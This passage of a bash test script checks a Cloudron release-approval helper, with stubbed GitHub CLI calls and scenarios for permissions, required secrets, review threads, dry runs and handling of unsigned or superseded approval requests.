#!/usr/bin/env bash
# SPDX-License-Identifier: MIT
# SPDX-FileCopyrightText: 2026 Marcus Quinn
set -euo pipefail
# Isolate non-reserve unit tests from host REST-core quota cache (GH#42055).
export AIDEVOPS_IGNORE_WORKER_RESERVE=1
TEST_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
SOURCE_DIR="${TEST_DIR}/.."
# shellcheck source=../cloudron-release-approval-helper.sh
source "${SOURCE_DIR}/cloudron-release-approval-helper.sh"
# Hermetic: expectations follow this runner's real approval launcher resolution.
APPROVAL_PREFIX=$(approval_cli_prefix)
TEST_ROOT=$(mktemp -d)
# Name the failing line when set -e aborts without an explicit FAIL assertion.
_suite_cleanup() {
	local rc=$?
	if [[ "$rc" -ne 0 ]]; then
		printf 'FAIL %s exited rc=%s near line %s (no assertion reported)\n' "$(basename "${BASH_SOURCE[0]}")" "$rc" "${_SUITE_LAST_LINE:-unknown}" >&2
	fi
	rm -rf "$TEST_ROOT"
	return "$rc"
}
trap '_SUITE_LAST_LINE=$LINENO' ERR
trap _suite_cleanup EXIT
export TEST_ROOT
SCRIPT_DIR="$TEST_ROOT"
cp "${SOURCE_DIR}/cloudron-release-evidence.py" "${SOURCE_DIR}/cloudron_caller_policy.py" "$TEST_ROOT/"
REPOS_FILE="${TEST_ROOT}/repos.json"
printf '%s\n' '{"initialized_repos":[{"slug":"owner/app","app_type":"cloudron-package"}]}' >"$REPOS_FILE"
HEAD_SHA=aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
OTHER_SHA=bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb
export HEAD_SHA OTHER_SHA
cat >"${TEST_ROOT}/approval-helper.sh" <<'STUB'
#!/usr/bin/env bash
[[ "$*" == 'verify issue 12 owner/app --require-authority' || "$*" == 'verify issue 11 owner/app --require-authority' ]] || exit 9
printf 'verify\n' >>"${TEST_ROOT}/calls"
case "$SCENARIO" in
unsigned | request_unsigned | request_retry | request_super_* | request_older_* | request_retired_* | policy_* | notice_*) printf 'NO_APPROVAL\n'; exit 1 ;;
api_error) printf 'API_ERROR\n'; exit 6 ;;
bad_exit) printf 'VERIFIED\n'; exit 6 ;;
stale) printf 'STALE_APPROVAL\n'; exit 2 ;;
*) printf 'VERIFIED\n' ;;
esac
STUB
cat >"${TEST_ROOT}/full-loop-helper.sh" <<'STUB'
#!/usr/bin/env bash
[[ "$*" == 'merge 7 owner/app --squash' && "$FULL_LOOP_EXPECTED_PR_HEAD_SHA" == "$HEAD_SHA" ]] || exit 9
printf 'merge\n' >>"${TEST_ROOT}/calls"
[[ "$SCENARIO" != merge_error ]] || exit 1
touch "${TEST_ROOT}/merged"
STUB
chmod +x "${TEST_ROOT}/approval-helper.sh" "${TEST_ROOT}/full-loop-helper.sh"

# An open unsigned request bound to PR #9 (another PR/head) at the given version.
linked_request_issues() {
	local number="$1" version="$2" body="" metadata="" created_at="${3:-}" since="${4:-}"
	metadata=$(jq -cn --arg head "$OTHER_SHA" --arg version "$version" --arg since "$since" \
		'{schema:1,repository:"owner/app",pr:9,head:$head,version:$version,upstream:"4.5.6",owns_hold:true} + (if $since != "" then {since:$since} else {} end)')
	body=$(printf '<!-- aidevops:cloudron-release-approval %s -->\n%s\n' "$version" "$metadata")
	jq -cn --arg body "$body" --argjson number "$number" --arg created "$created_at" \
		'[{number:$number,html_url:("https://example.invalid/issue/" + ($number | tostring)),body:$body} + (if $created != "" then {created_at:$created} else {} end)]'
	return 0
}

# PR #9 snapshot for linked-request scenarios: *_merged merges it, *_error fails.
linked_pull_json() {
	[[ "$SCENARIO" != *_error ]] || return 1
	if [[ "$SCENARIO" == *_merged ]]; then
		printf '{"merged":true,"state":"closed"}\n'
	else
		printf '{"merged":false,"state":"open"}\n'
	fi
	return 0
}

request_issues() {
	[[ "$SCENARIO" != request_issues_error ]] || return 1
	if [[ "$SCENARIO" == request_super_since ]]; then
		linked_request_issues 12 1.2.3 2020-01-02T00:00:00Z 2020-01-01T00:00:00Z
	elif [[ "$SCENARIO" == request_super_* ]]; then
		linked_request_issues 12 1.2.3 2020-01-01T00:00:00Z
	elif [[ "$SCENARIO" == request_older_* ]]; then
		linked_request_issues 11 1.2.2
	elif [[ "$SCENARIO" == request_existing || "$SCENARIO" == request_unsigned || "$SCENARIO" == request_signed || ("$SCENARIO" == request_retry && -f "${TEST_ROOT}/request") ]]; then
		jq -cn --rawfile body "${TEST_ROOT}/request" '[{number:12,html_url:"https://example.invalid/issue/12",body:$body}]'
	elif [[ "$SCENARIO" == request* ]]; then
		printf '[]\n'
	else
		gh api repos/owner/app/issues/12 | jq -c '[. + {number:12}]'
	fi
	return 0
}

pull_request_json() {
	local head="$HEAD_SHA" merged=false state=open labels='[]'
	if [[ "$SCENARIO" == request_bare_hold ]]; then
		labels='[{"name":"hold-for-review"}]'
	elif [[ "$SCENARIO" == request_retry && -f "${TEST_ROOT}/held-labels" ]]; then
		labels=$(<"${TEST_ROOT}/held-labels")
	fi
	[[ "$SCENARIO" != changed && "$SCENARIO" != policy_changed && "$SCENARIO" != request_retired_moved ]] || head="$OTHER_SHA"
	if [[ -f "${TEST_ROOT}/merged" || "$SCENARIO" == resumed || "$SCENARIO" == policy_resumed* ]]; then
		merged=true
		state=closed
	fi
	[[ "$SCENARIO" != pr_error ]] || return 1
	jq -cn --arg head "$head" --arg state "$state" --argjson merged "$merged" --arg scenario "$SCENARIO" --argjson labels "$labels" '
		{head:{sha:$head,repo:{full_name:"owner/app"}},base:{ref:"main",repo:{full_name:"owner/app"}},state:$state,merged:$merged,merge_commit_sha:$head,draft:false,labels:$labels,auto_merge:null}
		| if $scenario == "draft" then .draft = true
		  elif $scenario == "fork" then .head.repo.full_name = "other/app"
		  elif $scenario == "wrong_repo" then .base.repo.full_name = "other/app"
		  elif $scenario == "wrong_base" then .base.ref = "develop"
		  elif $scenario == "invalid_head" then .head.sha = "invalid"
		  elif $scenario == "closed" then .state = "closed"
		  elif $scenario == "request_no_verification" then .body = "## Runtime Testing\n\n- **Risk level:** Low\n"
		  else . end'
	return 0
}

# Release request issue #12; an outsider author must never reach the policy.
request_issue_json() {
	local body="" author=OWNER since=""
	case "$SCENARIO" in
	notice_superseded_since) since=2020-01-01T00:00:00Z ;;
	notice_future_since) since=2099-01-01T00:00:00Z ;;
	esac
	body=$(jq -cn --arg head "$HEAD_SHA" --arg since "$since" \
		'{schema:1,repository:"owner/app",pr:7,head:$head,version:"1.2.3",upstream:"4.5.6",owns_hold:true} + (if $since != "" then {since:$since} else {} end)')
	[[ "$SCENARIO" != policy_outsider_request ]] || author=CONTRIBUTOR
	local created=''
	case "$SCENARIO" in
	notice_young | notice_superseded_since | notice_future_since) created=$(date -u +%Y-%m-%dT%H:%M:%SZ) ;;
	notice_*) created=2020-01-01T00:00:00Z ;;
	policy_changed)
		created=2020-01-01T00:00:00Z
		body=$'<!-- aidevops:cloudron-release-approval 1.2.3 -->\n'"$body"
		;;
	esac
	jq -cn --arg body "$body" --arg author "$author" --arg created "$created" \
		'{state:"open",author_association:$author,body:$body,labels:[{name:"release-approval-required"}]} + (if $created == "" then {} else {created_at:$created} end)'
	return 0
}

# Comments on request issue #12; the merge-authority record is OWNER-trusted
# unless the scenario plants an outsider copy.
request_comments_json() {
	local author=OWNER
	case "$SCENARIO" in
	policy_resumed_recorded | policy_resumed_outsider_record)
		[[ "$SCENARIO" != policy_resumed_outsider_record ]] || author=CONTRIBUTOR
		jq -cn --arg head "$HEAD_SHA" --arg author "$author" \
			'[{author_association:$author,body:("<!-- aidevops:cloudron-release-merge-authority " + $head + " policy #50 -->\nMerged")}]'
		;;
	*) printf '[]\n' ;;
	esac
	return 0
}

# Comments on held PR #7; only notice_posted carries the trusted notice marker.
pr_comments_json() {
	if [[ "$SCENARIO" == notice_posted ]]; then
		jq -cn --arg head "$HEAD_SHA" '[{author_association:"OWNER",body:("<!-- aidevops:cloudron-release-unsigned-notice " + $head + " -->\nnotice")}]'
	else
		printf '[]\n'
	fi
	return 0
}

# GH#39648: review-bot thread gate; open threads only where a scenario plants them.
review_threads_response() {
	local nodes='[]'
	[[ "$SCENARIO" != threads_error ]] || return 1
	if [[ "$SCENARIO" == threads_open || "$SCENARIO" == request_threads ]]; then
		nodes='[{"isResolved":false,"comments":{"nodes":[{"author":{"login":"coderabbitai"}}]}}]'
	fi
	jq -cn --argjson nodes "$nodes" '{data:{repository:{pullRequest:{reviewThreads:{pageInfo:{hasNextPage:false},nodes:$nodes}}}}}'
	return 0
}

# GH#39742: release_checks reads the paginated, slurped GraphQL check rollup
# of the PR head (its oid follows pull_request_json's head).
checks_rollup_response() {
	local head="$HEAD_SHA" conclusion=SUCCESS
	[[ "$SCENARIO" != checks_error ]] || return 1
	[[ "$SCENARIO" != preflight_skipped ]] || conclusion=SKIPPED
	[[ "$SCENARIO" != changed && "$SCENARIO" != policy_changed && "$SCENARIO" != request_retired_moved ]] || head="$OTHER_SHA"
	jq -cn --arg head "$head" --arg conclusion "$conclusion" '
		def run($name; $state): {__typename:"CheckRun",name:$name,status:"COMPLETED",conclusion:$state,startedAt:"2026-01-01T00:00:00Z",detailsUrl:"",checkSuite:{workflowRun:{event:"pull_request",workflow:{name:"Cloudron Catalog Publication"}}}};
		[{data:{repository:{pullRequest:{commits:{nodes:[{commit:{oid:$head,statusCheckRollup:{contexts:{pageInfo:{hasNextPage:false},
			nodes:[run("preflight"; $conclusion), run("publish"; "SKIPPED")]}}}}]}}}}}]'
	return 0
}

close_request_issue() {
	[[ "$SCENARIO" != close_error ]] || return 1
	if [[ "$SCENARIO" == policy_changed ]]; then
		request_issue_json | jq -c '. + {number:12,state:"closed",state_reason:"not_planned",closed_at:(now|todate)}' >"${TEST_ROOT}/retired"
	fi
	return 0
}

retired_requests() {
	local version=1.2.3
	case "$SCENARIO" in
	request_retired_moved) jq -c '[.]' "${TEST_ROOT}/retired" ;;
	request_retired_*)
		[[ "$SCENARIO" != request_retired_other ]] || version=1.2.2
		linked_request_issues 11 "$version" 2020-01-02T00:00:00Z 2020-01-01T00:00:00Z |
			jq -c --arg scenario "$SCENARIO" 'map(. + {author_association:"OWNER",state:"closed",state_reason:"not_planned",
				closed_at:(if $scenario == "request_retired_stale" then "2020-01-03T00:00:00Z" else now|todate end)})'
		;;
	*) printf '[]\n' ;;
	esac
	return 0
}

catalog_versions_json() {
	[[ "$SCENARIO" != catalog_error ]] || return 1
	if [[ "$SCENARIO" == request* ]]; then
		printf '{"versions":{"1.2.2":{"manifest":{"version":"1.2.2"}}}}\n'
	else
		printf '{"versions":{"1.2.3":{"manifest":{"version":"1.2.3"}}}}\n'
	fi
	return 0
}

gh() {
	local command="$1" target="${2:-}"
	printf '%s\n' "$*" >>"${TEST_ROOT}/calls"
	case "$command $target" in
	'api repos/owner/app/rules/branches/main')
		[[ "$SCENARIO" != rules_error ]] || return 1
		# Only rules that block a direct job-token push make the PAT required.
		case "$SCENARIO" in
		missing_secret | secret_error | pat_present) printf '[{"type":"deletion"},{"type":"pull_request"}]\n' ;;
		*) printf '[{"type":"non_fast_forward"},{"type":"deletion"}]\n' ;;
		esac
		;;
	'secret list')
		[[ "$*" == 'secret list --repo owner/app --app actions --json name' ]] || return 9
		[[ "$SCENARIO" != secret_error ]] || return 1
		if [[ "$SCENARIO" == missing_secret ]]; then
			printf '[{"name":"OTHER_SECRET"}]\n'
		else
			printf '[{"name":"CLOUDRON_RELEASE_PAT"}]\n'
		fi
		;;
	'api repos/owner/app')
		[[ "$SCENARIO" != permission_error ]] || return 1
		if [[ "$SCENARIO" == no_permission ]]; then
			printf 'false\n'
		else
			printf 'true\n'
		fi
		;;
	'api repos/owner/app/issues?state=closed&labels=release-approval-required&'*) retired_requests ;;
	'api repos/owner/app/issues?'*) request_issues ;;
	'api repos/owner/app/issues/12/comments?'*) request_comments_json ;;
	'api repos/owner/app/issues/12') request_issue_json ;;
	'api repos/owner/app/issues/7/comments?'*) pr_comments_json ;;
	'api repos/owner/app/pulls/7') pull_request_json || return 1 ;;
	'api repos/owner/app/pulls/9') linked_pull_json || return 1 ;;
	'api repos/owner/app/contents/CloudronManifest.json?ref=main') printf '{"version":"1.2.2","upstreamVersion":"4.5.5","changelog":"file://CHANGELOG"}\n' ;;
	'api repos/owner/app/contents/CloudronManifest.json?'*) printf '{"version":"1.2.3","upstreamVersion":"4.5.6","changelog":"file://CHANGELOG"}\n' ;;
	'api repos/owner/app/contents/.github/workflows/cloudron-catalog-publish.yml?'*)
		printf 'jobs:\n  catalog:\n    uses: marcusquinn/aidevops/.github/workflows/cloudron-catalog-publish-reusable.yml@%s\n    with:\n      aidevops_ref: %s\n' "$HEAD_SHA" "$HEAD_SHA"
		[[ "$SCENARIO" == missing_pass ]] || printf "    secrets:\n      CLOUDRON_RELEASE_PAT: \${{ secrets.CLOUDRON_RELEASE_PAT }}\n"
		;;
	'api repos/owner/app/contents/CHANGELOG?'*)
		# A changelog example must never make an unfinished request look finalized.
		# shellcheck disable=SC2016 # Markdown command backticks are literal.
		printf '[1.2.3]\n* Upgrade upstream\nMaintainer command: `sudo aidevops approve issue 12 owner/app`\n\n[1.2.2]\n* Old entry\n'
		;;
	'api repos/owner/app/contents/CloudronVersions.json?'*) catalog_versions_json || return 1 ;;
	'api repos/owner/app/git/ref/tags/v1.2.3') jq -cn --arg sha "$HEAD_SHA" '{object:{sha:$sha}}' ;;
	'api repos/owner/app/releases/tags/v1.2.3') printf '{"tag_name":"v1.2.3","draft":false,"html_url":"https://example.invalid/release"}\n' ;;
	'api repos/owner/app/compare/'*) printf 'ahead\n' ;;
	'api repos/owner/app/actions/workflows/'*)
		if [[ "$SCENARIO" == catalog_error ]]; then
			printf '{"workflow_runs":[]}\n'
		else
			jq -cn --arg sha "$HEAD_SHA" --arg scenario "$SCENARIO" '
				{workflow_runs:[{id:1,head_sha:$sha,status:"completed",conclusion:"success"}]}
				| if $scenario == "run_in_progress" then .workflow_runs[0] |= (.status = "in_progress" | .conclusion = null)
				  elif $scenario == "run_failed" then .workflow_runs[0].conclusion = "failure"
				  else . end'
		fi
		;;
	'issue close') close_request_issue || return 1 ;;
	'api repos/owner/app/labels?'*)
		[[ "$SCENARIO" != request_labels_error ]] || return 1
		# GH#36292: a package repo without aidevops system labels.
		if [[ "$SCENARIO" == request ]]; then
			printf 'release-approval-required\nbug\n'
		else
			printf 'release-approval-required\nhold-for-review\nno-auto-dispatch\n'
		fi
		;;
	'label create') return 0 ;;
	'api graphql')
		if [[ "$*" == *statusCheckRollup* ]]; then
			checks_rollup_response || return 1
		else
			review_threads_response || return 1
		fi
		;;
	# No held worker PRs: approval processing alone (GH#36268 cases run below).
	'pr list')
		if [[ "$SCENARIO" == request_retry ]]; then
			jq -cn --arg head "$HEAD_SHA" --slurpfile labels "${TEST_ROOT}/held-labels" '[{number:7,isDraft:false,isCrossRepository:false,headRefOid:$head,labels:$labels[0],closingIssuesReferences:[]}]'
		else
			printf '[]\n'
		fi
		;;
	*)
		printf 'Unexpected gh call: %s\n' "$*" >&2
		return 9
		;;
	esac
	return 0
}

gh_pr_edit_safe() {
	printf 'pr-edit %s\n' "$*" >>"${TEST_ROOT}/calls"
	if [[ "$SCENARIO" == request_create_error || "$SCENARIO" == request_retry ]]; then
		[[ "$*" == '7 --repo owner/app --add-label release-approval-required --add-label hold-for-review' ]] || return 9
		printf '[{"name":"release-approval-required"},{"name":"hold-for-review"}]\n' >"${TEST_ROOT}/held-labels"
	fi
	return 0
}

gh_issue_comment() {
	local body=""
	body=$(</dev/stdin)
	printf 'comment %s\n' "$body" >>"${TEST_ROOT}/calls"
	return 0
}

gh_pr_comment() {
	local body=""
	body=$(</dev/stdin)
	printf 'pr-notice %s\n' "$body" >>"${TEST_ROOT}/calls"
	return 0
}

gh_create_issue() {
	local body=""
	body=$(</dev/stdin)
	[[ "$SCENARIO" != request_create_error ]] || return 1
	printf '%s\n' "$body" >"${TEST_ROOT}/request"
	printf 'create %s\n' "$*" >>"${TEST_ROOT}/calls"
	if [[ "$SCENARIO" == request_bad_url ]]; then
		printf 'https://example.invalid/issue/not-a-number\n'
	else
		printf 'https://example.invalid/issue/12\n'
	fi
	return 0
}

gh_issue_edit_safe() {
	local body=""
	body=$(</dev/stdin)
	[[ "$*" == '12 --repo owner/app --body-file -' ]] || return 9
	printf 'issue-edit %s\n' "$*" >>"${TEST_ROOT}/calls"
	[[ "$SCENARIO" != request_edit_error ]] || return 1
	printf '%s\n' "$body" >"${TEST_ROOT}/request"
	return 0
}

run_case() {
	local scenario="$1" expected_rc="$2" merge_expected="$3" comment_expected="$4" close_expected="$5"
	export SCENARIO="$scenario"
	rm -f "${TEST_ROOT}/merged"
	: >"${TEST_ROOT}/calls"
	local rc=0 calls=""
	release_process true || rc=$?
	[[ "$rc" -eq "$expected_rc" ]] || {
		printf 'FAIL %s rc=%s\n' "$scenario" "$rc"
		return 1
	}
	calls=$(<"${TEST_ROOT}/calls")
	local merged=false commented=false closed=false
	[[ "$calls" != *$'\nmerge'* ]] || merged=true
	[[ "$calls" != *'comment '* ]] || commented=true
	[[ "$calls" != *'issue close '* ]] || closed=true
	[[ "$merged" == "$merge_expected" && "$commented" == "$comment_expected" && "$closed" == "$close_expected" ]] || return 1
	printf 'PASS %s\n' "$scenario"
	return 0
}

run_request_error() {
	local scenario="$1" expected="$2" registration="${3:-}"
	local repo="${4:-owner/app}" pr="${5:-7}" rc=0 output="" calls=""
	export SCENARIO="$scenario"
	[[ -n "$registration" ]] || registration='{"slug":"owner/app","app_type":"cloudron-package"}'
	jq -cn --argjson registration "$registration" '{initialized_repos:[$registration]}' >"$REPOS_FILE"
	: >"${TEST_ROOT}/calls"
	output=$(release_request "$repo" "$pr" 2>&1) || rc=$?
	[[ "$rc" -eq 1 && "$output" == *"ERROR: ${expected}"* ]] || {
		printf 'FAIL %s rc=%s output=%s\n' "$scenario" "$rc" "$output"
		return 1
	}
	calls=$(<"${TEST_ROOT}/calls")
	[[ "$calls" != *statusCheckRollup* && "$calls" != *'label create'* && "$calls" != *'pr-edit '* && "$calls" != *'create '* ]] || return 1
	printf 'PASS request %s: %s\n' "$scenario" "$output"
	return 0
}

run_request_error invalid_repo 'Repository must be in owner/repo format.' '{}' invalid
run_request_error invalid_pr 'PR number must be a positive integer.' '{}' owner/app 0
run_request_error unregistered 'Repository owner/app is not registered as a maintained cloudron-package.' '{}'
run_request_error wrong_app_type 'Repository owner/app is not registered as a maintained cloudron-package.' '{"slug":"owner/app","app_type":"other"}'
run_request_error not_maintained 'Repository owner/app is not registered as a maintained cloudron-package.' '{"slug":"owner/app","app_type":"cloudron-package","maintenance":false}'
run_request_error permission_error 'Unable to verify admin/maintain permission for owner/app.'
run_request_error no_permission 'Admin or maintain permission is required for owner/app.'
run_request_error rules_error 'Unable to read branch rules for main in owner/app; no approval request or merge.'
run_request_error secret_error 'Unable to verify CLOUDRON_RELEASE_PAT in owner/app; no approval request or merge.'
run_request_error missing_secret 'owner/app is missing CLOUDRON_RELEASE_PAT'
run_request_error pr_error 'Unable to read PR #7 in owner/app.'
run_request_error draft 'PR #7 is a draft or its draft status is unavailable. Run: gh pr ready 7 --repo owner/app; then wait for re-triggered checks to pass.'
run_request_error fork 'PR #7 must be a same-repository PR against main in owner/app.'
run_request_error wrong_repo 'PR #7 must be a same-repository PR against main in owner/app.'
run_request_error wrong_base 'PR #7 must be a same-repository PR against main in owner/app.'
run_request_error invalid_head 'PR #7 has an invalid head SHA.'
run_request_error closed 'PR #7 must be open before requesting approval.'
export SCENARIO=missing_pass
if release_request owner/app 7; then exit 1; fi
printf 'PASS missing caller secret forwarding refuses approval\n'

run_case unsigned 0 false false false
run_case api_error 1 false false false
run_case bad_exit 1 false false false
run_case stale 0 false false false
run_case changed 0 false true false
run_case missing_secret 1 false false false
run_case secret_error 1 false false false
run_case rules_error 1 false false false
run_case pat_present 0 true true true
# The baseline rules publish with the job token: no secret lookup at all.
grep -q 'secret list' "${TEST_ROOT}/calls" || exit 1
run_case approved 0 true true true
if grep -q 'secret list' "${TEST_ROOT}/calls"; then exit 1; fi
printf 'PASS baseline rules need no CLOUDRON_RELEASE_PAT\n'
run_case missing_pass 1 false false false
run_case approved 0 true true true
run_case checks_error 1 false false false
run_case preflight_skipped 1 false false false
run_case merge_error 1 true false false
grep -q -- '--add-label hold-for-review' "${TEST_ROOT}/calls"
printf 'PASS failed merge restores hold\n'
run_case resumed 0 false true true
run_case catalog_error 0 true false false
run_case run_in_progress 0 true false false
run_case run_failed 1 true false false
run_case close_error 1 true false true
printf 'PASS close failure posts no approval-invalidating comment\n'

# An old unsigned non-routine request earns one PR notice per head, never an
# issue comment (which could stale the signature); young, signed and already
# noticed requests earn none.
assert_notice() {
	local scenario="$1" expected="$2" count=0 calls=''
	run_case "$scenario" 0 false false false || return 1
	calls=$(<"${TEST_ROOT}/calls")
	[[ "$calls" != *'comment '* || "$calls" == *'pr-notice '* ]] || return 1
	count=$(printf '%s\n' "$calls" | grep -c '^pr-notice ' || true)
	[[ "$count" -eq "$expected" ]] || {
		printf 'FAIL %s notices=%s expected=%s\n' "$scenario" "$count" "$expected"
		return 1
	}
	if [[ "$expected" -eq 1 ]]; then
		[[ "$calls" == *'approve issue 12 owner/app'* && "$calls" != *$'\ncomment '* ]] || return 1
	fi
	return 0
}
assert_notice notice_old 1
assert_notice notice_superseded_since 1
assert_notice notice_future_since 0
assert_notice notice_posted 0
assert_notice notice_young 0
assert_notice unsigned 0
printf 'PASS unsigned-request notice: once per head, PR-only, age-gated, preserves superseded wait age\n'

# GH#39648: open (or uncountable) review-bot threads keep the hold without a
# toggle or merge attempt, and queue one targeted response for the held PR.
cat >"${TEST_ROOT}/pr-review-thread-response-scanner.sh" <<'STUB'
#!/usr/bin/env bash
printf 'scanner %s\n' "$*" >>"${TEST_ROOT}/calls"
exit 0
STUB
chmod +x "${TEST_ROOT}/pr-review-thread-response-scanner.sh"
jq -cn --arg path "$TEST_ROOT" '{initialized_repos:[{slug:"owner/app",app_type:"cloudron-package",path:$path}]}' >"$REPOS_FILE"
for scenario in threads_open threads_error; do
	run_case "$scenario" 0 false false false
	if grep -q '^pr-edit ' "${TEST_ROOT}/calls"; then exit 1; fi
	grep -qx "scanner dispatch-pr owner/app ${TEST_ROOT} 7" "${TEST_ROOT}/calls"
done
printf 'PASS approved release with open review-bot threads keeps its hold and queues a response\n'
export SCENARIO=request_threads
: >"${TEST_ROOT}/calls"
rc=0
release_request owner/app 7 >/dev/null 2>&1 || rc=$?
[[ "$rc" -eq 3 ]]
if grep -Eq '^(pr-edit |create |label create )' "${TEST_ROOT}/calls"; then exit 1; fi
printf 'PASS request waits for resolved review-bot threads before any hold or issue write\n'
export SCENARIO=threads_open
: >"${TEST_ROOT}/calls"
output=$(release_process false 2>/dev/null)
[[ "$output" == *'merge would wait for resolved review-bot threads on PR #7 (dry run)'* ]]
if grep -Eq 'merge$|pr-edit|comment |issue close|^scanner ' "${TEST_ROOT}/calls"; then exit 1; fi
rm -f "${TEST_ROOT}/pr-review-thread-response-scanner.sh"
printf 'PASS dry run reports the review-bot thread wait and never writes or dispatches\n'

export SCENARIO=approved
: >"${TEST_ROOT}/calls"
release_process false
if grep -Eq 'merge$|pr-edit|comment |issue close' "${TEST_ROOT}/calls"; then exit 1; fi
printf 'PASS dry run never writes\n'
main process --repo owner/app --issue 12
if grep -Eq 'merge$|pr-edit|comment |issue close' "${TEST_ROOT}/calls"; then exit 1; fi
printf 'PASS scoped dry run retains approval checks and never writes\n'
# A PR body with a Risk level but no Verification line fails before any write.
export SCENARIO=request_no_verification
: >"${TEST_ROOT}/calls"
rm -f "${TEST_ROOT}/request"
rc=0
release_request owner/app 7 >/dev/null 2>"${TEST_ROOT}/err" || rc=$?
[[ "$rc" -ne 0 ]]
grep -q 'no recognized verification level' "${TEST_ROOT}/err"
if grep -Eq '^(pr-edit |create |label create |issue-edit )' "${TEST_ROOT}/calls" || [[ -f "${TEST_ROOT}/request" ]]; then exit 1; fi
printf 'PASS request refuses a PR body without Runtime Testing verification before any write\n'
export SCENARIO=request
rm -f "${TEST_ROOT}/merged"
request_output=$(release_request owner/app 7)
[[ "$request_output" == "https://example.invalid/issue/12"$'\n'"APPROVAL_COMMAND=${APPROVAL_PREFIX} approve issue 12 owner/app" ]]
grep -q 'issue-edit 12 --repo owner/app --body-file -' "${TEST_ROOT}/calls"
grep -qF "Maintainer command: \`${APPROVAL_PREFIX} approve issue 12 owner/app\`" "${TEST_ROOT}/request"
grep -q -- '--label no-auto-dispatch' "${TEST_ROOT}/calls"
if grep -q -- '--label auto-dispatch' "${TEST_ROOT}/calls"; then exit 1; fi
# GH#36292: only absent labels are created, before the first PR label write.
grep -q '^label create hold-for-review --repo owner/app ' "${TEST_ROOT}/calls"
grep -q '^label create no-auto-dispatch --repo owner/app ' "${TEST_ROOT}/calls"
if grep -q '^label create release-approval-required ' "${TEST_ROOT}/calls"; then exit 1; fi
[[ "$(grep -n '^label create no-auto-dispatch ' "${TEST_ROOT}/calls" | cut -d: -f1)" -lt "$(grep -n '^pr-edit ' "${TEST_ROOT}/calls" | cut -d: -f1)" ]]
grep -q 'cloudron-release-approval 1.2.3' "${TEST_ROOT}/request"
grep -q "$HEAD_SHA" "${TEST_ROOT}/request"
if grep -q 'Old entry' "${TEST_ROOT}/request"; then exit 1; fi
printf 'PASS request records exact head, changelog and dispatch hold\n'

# A converged repo costs one label read and no label writes.
export SCENARIO=request_converged
: >"${TEST_ROOT}/calls"
release_request owner/app 7 >/dev/null
if grep -q '^label create ' "${TEST_ROOT}/calls"; then exit 1; fi
# Unknown label state fails closed before any hold or issue write.
export SCENARIO=request_labels_error
: >"${TEST_ROOT}/calls"
rc=0
output=$(release_request owner/app 7 2>&1) || rc=$?
[[ "$rc" -eq 4 && "$output" == *'Unable to provision release approval labels in owner/app'* ]]
[[ "$output" == *'--add-label release-approval-required --add-label hold-for-review'* ]]
if grep -Eq '^(label create |pr-edit |create )' "${TEST_ROOT}/calls"; then exit 1; fi
printf 'PASS request provisions only missing labels and fails closed on unknown label state\n'

# An already finalized request is read-only, preserving its signed digest.
export SCENARIO=request_existing
: >"${TEST_ROOT}/calls"
[[ "$(release_request owner/app 7)" == "$request_output" ]]
if grep -Eq 'create |issue-edit |verify' "${TEST_ROOT}/calls"; then exit 1; fi
printf 'PASS repeated request returns the ready command without editing\n'

for scenario in request_bad_url request_edit_error; do
	export SCENARIO="$scenario"
	rc=0
	output=$(release_request owner/app 7) || rc=$?
	[[ "$rc" -eq 1 && -z "$output" ]]
done
printf 'PASS invalid URL and failed finalization expose no approval command\n'

# The failed edit above left an unfinished issue. Never rewrite it if signed.
export SCENARIO=request_signed
: >"${TEST_ROOT}/calls"
if release_request owner/app 7; then exit 1; fi
if grep -q 'issue-edit ' "${TEST_ROOT}/calls"; then exit 1; fi
export SCENARIO=request_unsigned
[[ "$(release_request owner/app 7)" == "$request_output" ]]
grep -qF "Maintainer command: \`${APPROVAL_PREFIX} approve issue 12 owner/app\`" "${TEST_ROOT}/request"
if grep -q 'Request finalization pending\.' "${TEST_ROOT}/request"; then exit 1; fi
grep -q 'issue-edit 12 --repo owner/app --body-file -' "${TEST_ROOT}/calls"
printf 'PASS interrupted unsigned request recovers; signed body is not rewritten\n'

# GH#36402: a failed create leaves both labels; repo-wide processing retries
# a non-worker PR once, without a signature or permission to release its hold.
export SCENARIO=request_create_error
rm -f "${TEST_ROOT}/request" "${TEST_ROOT}/held-labels"
: >"${TEST_ROOT}/calls"
if release_request owner/app 7; then exit 1; fi
[[ ! -f "${TEST_ROOT}/request" ]]
jq -e 'any(.[]; .name == "release-approval-required") and any(.[]; .name == "hold-for-review")' "${TEST_ROOT}/held-labels" >/dev/null
export SCENARIO=request_retry
release_process false
[[ ! -f "${TEST_ROOT}/request" ]]
release_process true
[[ -f "${TEST_ROOT}/request" ]]
release_process true
[[ "$(grep -c '^create ' "${TEST_ROOT}/calls")" -eq 1 ]]
if grep -Eq 'merge$|--remove-label|issue close' "${TEST_ROOT}/calls"; then exit 1; fi
printf 'PASS interrupted request retries exactly once and retains unsigned hold\n'
export SCENARIO=request_issues_error
rc=0
output=$(main request owner/app 7 2>&1) || rc=$?
[[ "$rc" -eq 4 && "$output" == *'--add-label release-approval-required --add-label hold-for-review'* ]]
printf 'PASS pre-hold API failure preserves distinct CLI recovery status\n'
export SCENARIO=request_bare_hold
: >"${TEST_ROOT}/calls"
if release_request owner/app 7; then exit 1; fi
if grep -Eq '^pr-edit |^create ' "${TEST_ROOT}/calls"; then exit 1; fi
printf 'PASS bare unrelated hold still refuses request\n'

# GH#42907: unsigned requests whose linked PR is merged (or unverifiable) are
# never superseded; unmerged ones still are.
for scenario in request_super_merged request_super_error; do
	export SCENARIO="$scenario"
	: >"${TEST_ROOT}/calls"
	rc=0
	output=$(release_request owner/app 7 2>&1) || rc=$?
	[[ "$rc" -eq 1 && "$output" == *'already-merged PR'* ]]
	if grep -Eq '^comment |^issue close |^create ' "${TEST_ROOT}/calls"; then exit 1; fi
done
printf 'PASS same-version request bound to a merged or unverifiable PR is not superseded\n'
export SCENARIO=request_super_unmerged
: >"${TEST_ROOT}/calls"
release_request owner/app 7 >/dev/null
grep -q '^comment Superseded by a new request for PR #7' "${TEST_ROOT}/calls"
grep -q '^issue close 12 ' "${TEST_ROOT}/calls"
grep -Fq '"since":"2020-01-01T00:00:00Z"' "${TEST_ROOT}/request"
printf 'PASS same-version unmerged unsigned request is superseded and preserves initial created_at as since\n'
export SCENARIO=request_super_since
: >"${TEST_ROOT}/calls"
release_request owner/app 7 >/dev/null
